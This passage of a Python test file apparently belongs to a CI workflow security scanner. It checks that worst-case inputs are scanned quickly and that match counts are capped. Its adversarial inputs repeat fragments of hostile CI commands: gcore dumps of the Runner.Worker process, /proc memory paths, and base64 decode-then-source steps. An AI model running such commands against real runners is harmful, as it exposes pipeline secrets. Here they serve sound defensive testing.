    'gcore-runner-one-line': _filled('gcore -o Runner.Worke '),
    'runner-gcore-lines': _filled('Runner.Worker ' * 20 + 'gcor', '\n'),
    'split-path-lines': _filled('/proc/$P ' * 20 + 'x/me', '\n'),
    'cd-proc-lines': _filled('cd /proc/$P && ' * 12 + 'me', '\n'),
    'decode-then-source-lines': _filled('base64 -d > aa\nsource a', '\n'),
    'decode-then-source-one-line': _filled('base64 -d > aa && source a '),
}


class TestAdversarialTiming:
    # Generous for slow CI machines, and still far below the scan budget: a
    # regression to super-linear matching overshoots it by orders of magnitude.
    LIMIT_SECONDS = 20.0

    def test_limit_is_within_the_scan_budget(self):
        assert self.LIMIT_SECONDS < SCAN_TIME_BUDGET_SECONDS

    @pytest.mark.parametrize('name', sorted(ADVERSARIAL))
    def test_worst_case_input_is_scanned_quickly(self, scanner, name):
        text = ADVERSARIAL[name]
        assert MAX_INPUT_BYTES - 4096 < len(text) <= MAX_INPUT_BYTES
        start = time.perf_counter()
        report = scanner.scan_workflow(text, 'wf.yml')
        elapsed = time.perf_counter() - start
        assert 'error' not in report['results'], report['results'].get('error')
        assert elapsed < self.LIMIT_SECONDS, f"{name}: {elapsed:.1f}s"

    def test_tens_of_thousands_of_real_matches_are_capped_quickly(self, scanner):
        text = _filled(PIPE_TO_SHELL, '\n')
        assert text.count('\n') > 10000
        start = time.perf_counter()
        findings = findings_of(scanner.scan_workflow(text, 'wf.yml'))
        assert time.perf_counter() - start < self.LIMIT_SECONDS
        assert len(findings) == MAX_FINDINGS_PER_RULE and findings[-1]['truncated'] is True

    def test_tens_of_thousands_of_matches_on_one_line_are_one_finding(self, scanner):
        text = _filled(PIPE_TO_SHELL + ' ; ')
        start = time.perf_counter()
        findings = findings_of(scanner.scan_workflow(text, 'wf.yml'))
        assert time.perf_counter() - start < self.LIMIT_SECONDS
        assert [(f['rule_id'], f['location']['line']) for f in findings] == [(REMOTE, 1)]
